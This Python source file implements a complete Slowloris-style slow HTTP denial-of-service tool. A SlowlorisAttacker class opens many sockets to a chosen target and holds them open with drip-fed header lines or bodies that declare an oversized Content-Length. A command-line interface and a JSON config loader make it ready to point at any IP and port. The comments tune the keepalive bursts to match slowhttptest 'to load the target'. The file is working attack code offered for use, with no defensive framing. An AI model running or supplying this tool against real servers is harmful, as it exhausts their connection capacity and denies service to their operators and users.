import argparse
import datetime
import json
import selectors
import socket
import threading
import time


class SlowlorisAttacker:
    """
    Single-threaded, non-blocking event loop (selectors = epoll/poll/select),
    the same architecture slowhttptest itself uses: one connection is opened
    at a time at a smooth, continuous rate, follow-up (keepalive) fragments
    are sent to whichever connections are due on every loop tick, and every
    open socket is watched for readability (server data / server close) on
    every tick too -- all interleaved in one loop, nothing ever blocks
    anything else.
    """

    def __init__(self, target_ip, target_port, num_connections, header_interval, rate,
                 method="GET", path="/", headers=None, keepalive_name="X-a",
                 keepalive_value="b", mode="headers", payload=None, chunk_size=1,
                 connect_timeout=60.0, send_timeout=5.0, declared_body_multiplier=1_000_000,
                 verbose=True):
        self.target_ip = target_ip
        self.target_port = int(target_port)
        self.num_connections = int(num_connections)
        self.header_interval = float(header_interval)
        self.rate = max(1, int(rate))
        self.method = method
        self.path = path
        self.headers = headers or {"User-Agent": "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1)"}
        self.keepalive_name = keepalive_name
        self.keepalive_value = keepalive_value
        self.mode = mode
        self.payload = payload if payload is not None else b"X"
        self.chunk_size = max(1, int(chunk_size))
        self.connect_timeout = connect_timeout
        self.send_timeout = send_timeout
        self.declared_body_multiplier = declared_body_multiplier
        self.verbose = verbose

        self.lock = threading.Lock()
        self.stop_event = threading.Event()
        self.stats = {"attempted": 0, "connected": 0, "closed_by_server": 0, "send_errors": 0}

        self.sel = selectors.DefaultSelector()
        self.conns = {}
        self.sockets = self.conns  # kept for any external code that inspects attacker.sockets

    def build_request(self):
        host_value = self.target_ip
        extra_headers = []
        for k, v in self.headers.items():
            if k.lower() == "host":
                host_value = v
            else:
                extra_headers.append((k, v))
        lines = [f"{self.method} {self.path} HTTP/1.1", f"Host: {host_value}"]
        for k, v in extra_headers:
            lines.append(f"{k}: {v}")
        if self.mode == "body":
            declared_length = len(self.payload) * self.declared_body_multiplier
            lines.append(f"Content-Length: {declared_length}")
            return ("\r\n".join(lines) + "\r\n\r\n").encode()
        return ("\r\n".join(lines) + "\r\n").encode()

    def next_fragment(self, state):
        if self.mode == "body":
            pos = state.get("pos", 0)
            chunk = self.payload[pos:pos + self.chunk_size]
            if not chunk:
                pos = 0
                chunk = self.payload[pos:pos + self.chunk_size]
            state["pos"] = pos + len(chunk)
            return chunk
        return f"{self.keepalive_name}: {self.keepalive_value}\r\n".encode()

    def _open_one(self, now):
        with self.lock:
            self.stats["attempted"] += 1
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setblocking(False)
            sock.connect_ex((self.target_ip, self.target_port))
        except OSError:
            with self.lock:
                self.stats["send_errors"] += 1
            return
        state = {"phase": "connecting", "pending": b"",
                 "connect_deadline": now + self.connect_timeout}
        self.conns[sock] = state
        self.sel.register(sock, selectors.EVENT_WRITE, state)

    def _drop(self, sock, reason):
        state = self.conns.pop(sock, None)
        if state is None:
            return
        try:
            self.sel.unregister(sock)
        except (KeyError, ValueError):
            pass
        try:
            sock.close()
        except OSError:
            pass
        if reason is not None:
            with self.lock:
                self.stats[reason] += 1

    def _set_interest(self, sock, state, want_write):
        mask = selectors.EVENT_READ | selectors.EVENT_WRITE if want_write else selectors.EVENT_READ
        self.sel.modify(sock, mask, state)

    def _on_writable(self, sock, state, now):
        if state["phase"] == "connecting":
            err = sock.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
            if err != 0:
                self._drop(sock, "send_errors")
                return
            state["phase"] = "established"
            state["pending"] = self.build_request()
            with self.lock:
                self.stats["connected"] += 1

        if not state["pending"]:
            return
        try:
            sent = sock.send(state["pending"])
        except BlockingIOError:
            return
        except OSError:
            self._drop(sock, "closed_by_server")
            return
        state["pending"] = state["pending"][sent:]
        if not state["pending"]:
            self._set_interest(sock, state, want_write=False)

    def _on_readable(self, sock, state):
        try:
            data = sock.recv(4096)
        except BlockingIOError:
            return
        except OSError:
            self._drop(sock, "closed_by_server")
            return
        if data == b"":
            self._drop(sock, "closed_by_server")

    def run(self, duration):
        self.stop_event.clear()
        start = time.time()
        end_time = start + duration
        opened = 0
        accumulator = 0.0
        last_tick = start
        last_report = start
        last_followup_tick = 0

        while time.time() < end_time and not self.stop_event.is_set():
            now = time.time()

            accumulator += (now - last_tick) * self.rate
            last_tick = now
            while opened < self.num_connections and accumulator >= 1.0:
                self._open_one(now)
                opened += 1
                accumulator -= 1.0

            # Match slowhttptest's own behaviour: follow-up fragments are not
            # scheduled per-connection relative to when each socket happened
            # to open -- they fire for every established connection at once,
            # on the same global clock tick (every header_interval seconds
            # since the attack started). A per-connection schedule spreads
            # the keepalive traffic out smoothly over time; the real tool's
            # synchronized bursts are what actually load the target at once.
            current_tick = int((now - start) // self.header_interval)
            fire_global_tick = current_tick > last_followup_tick
            if fire_global_tick:
                last_followup_tick = current_tick

            for sock, state in list(self.conns.items()):
                if state["phase"] == "connecting" and now > state["connect_deadline"]:
                    self._drop(sock, "send_errors")
                elif state["phase"] == "established" and fire_global_tick and not state["pending"]:
                    state["pending"] = self.next_fragment(state)
                    self._set_interest(sock, state, want_write=True)

            for key, mask in self.sel.select(timeout=0.2):
                sock = key.fileobj
                state = self.conns.get(sock)
                if state is None:
                    continue
                if mask & selectors.EVENT_WRITE:
                    self._on_writable(sock, state, time.time())
                if sock in self.conns and (mask & selectors.EVENT_READ):
                    self._on_readable(sock, self.conns[sock])

            if self.verbose and now - last_report >= 1.0:
                with self.lock:
                    print(f"opened={opened}/{self.num_connections} alive={len(self.conns)} "
                          f"closed_by_server={self.stats['closed_by_server']} "
                          f"send_errors={self.stats['send_errors']}")
                last_report = now

        self.stop()
        return dict(self.stats)

    def stop(self):
        self.stop_event.set()
        for sock in list(self.conns.keys()):
            self._drop(sock, None)
        try:
            self.sel.close()
        except OSError:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target-ip")
    ap.add_argument("--target-port", type=int)
    ap.add_argument("--num-connections", type=int)
    ap.add_argument("--header-interval", type=float)
    ap.add_argument("--rate", type=int)
    ap.add_argument("--duration", type=int)
    ap.add_argument("--method", default="GET")
    ap.add_argument("--path", default="/")
    ap.add_argument("--headers-json", default=None)
    ap.add_argument("--keepalive-name", default="X-a")
    ap.add_argument("--keepalive-value", default="b")
    ap.add_argument("--mode", choices=["headers", "body"], default="headers")
    ap.add_argument("--payload", default=None)
    ap.add_argument("--payload-file", default=None)
    ap.add_argument("--chunk-size", type=int, default=1)
    ap.add_argument("--connect-timeout", type=float, default=60.0)
    ap.add_argument("--send-timeout", type=float, default=5.0)
    ap.add_argument("--declared-body-multiplier", type=int, default=1_000_000)
    ap.add_argument("--quiet", action="store_true")
    ap.add_argument("--config", default=None)
    ap.add_argument("--config-json", default=None)
    args = ap.parse_args()

    if args.config or args.config_json:
        try:
            raw = open(args.config).read() if args.config else args.config_json
            cfg = json.loads(raw)
        except (OSError, json.JSONDecodeError) as e:
            ap.error(f"--config/--config-json: could not read valid JSON ({e})")
        missing = [k for k in ("target_ip", "target_port", "num_connections",
                                "header_interval", "rate", "duration") if k not in cfg]
        if missing:
            ap.error(f"--config/--config-json: missing required keys: {', '.join(missing)}")
        payload = cfg.get("payload")
        if payload is not None:
            payload = payload.encode()
        attacker = SlowlorisAttacker(
            target_ip=cfg["target_ip"],
            target_port=cfg["target_port"],
            num_connections=cfg["num_connections"],
            header_interval=cfg["header_interval"],
            rate=cfg["rate"],
            method=cfg.get("method", "GET"),
            path=cfg.get("path", "/"),
            headers=cfg.get("headers"),
            keepalive_name=cfg.get("keepalive_name", "X-a"),
            keepalive_value=cfg.get("keepalive_value", "b"),
            mode=cfg.get("mode", "headers"),
            payload=payload,
            chunk_size=cfg.get("chunk_size", 1),
            connect_timeout=cfg.get("connect_timeout", 60.0),
            send_timeout=cfg.get("send_timeout", 5.0),
            declared_body_multiplier=cfg.get("declared_body_multiplier", 1_000_000),
            verbose=not cfg.get("quiet", False),
        )
        duration = cfg["duration"]
    else:
        required = ["target_ip", "target_port", "num_connections", "header_interval", "rate", "duration"]
        missing = [r for r in required if getattr(args, r) is None]
        if missing:
            ap.error("the following arguments are required: --" + ", --".join(m.replace("_", "-") for m in missing))

        headers = None
        if args.headers_json:
            try:
                headers = json.loads(args.headers_json)
            except json.JSONDecodeError as e:
                ap.error(f"--headers-json: not valid JSON ({e})")

        payload = None
        if args.payload_file:
            with open(args.payload_file, "rb") as f:
                payload = f.read()
        elif args.payload is not None:
            payload = args.payload.encode()

        attacker = SlowlorisAttacker(
            target_ip=args.target_ip,
            target_port=args.target_port,
            num_connections=args.num_connections,
            header_interval=args.header_interval,
            rate=args.rate,
            method=args.method,
            path=args.path,
            headers=headers,
            keepalive_name=args.keepalive_name,
            keepalive_value=args.keepalive_value,
            mode=args.mode,
            payload=payload,
            chunk_size=args.chunk_size,
            connect_timeout=args.connect_timeout,
            send_timeout=args.send_timeout,
            declared_body_multiplier=args.declared_body_multiplier,
            verbose=not args.quiet,
        )
        duration = args.duration

    try:
        stats = attacker.run(duration)
    except KeyboardInterrupt:
        attacker.stop()
        with attacker.lock:
            stats = dict(attacker.stats)

    stats["connect_success_rate_pct"] = round(100 * stats["connected"] / stats["attempted"], 1) if stats["attempted"] else 0.0
    stats["timestamp"] = datetime.datetime.now().isoformat(timespec="seconds")

    print(json.dumps(stats, indent=2))


if __name__ == "__main__":
    main()
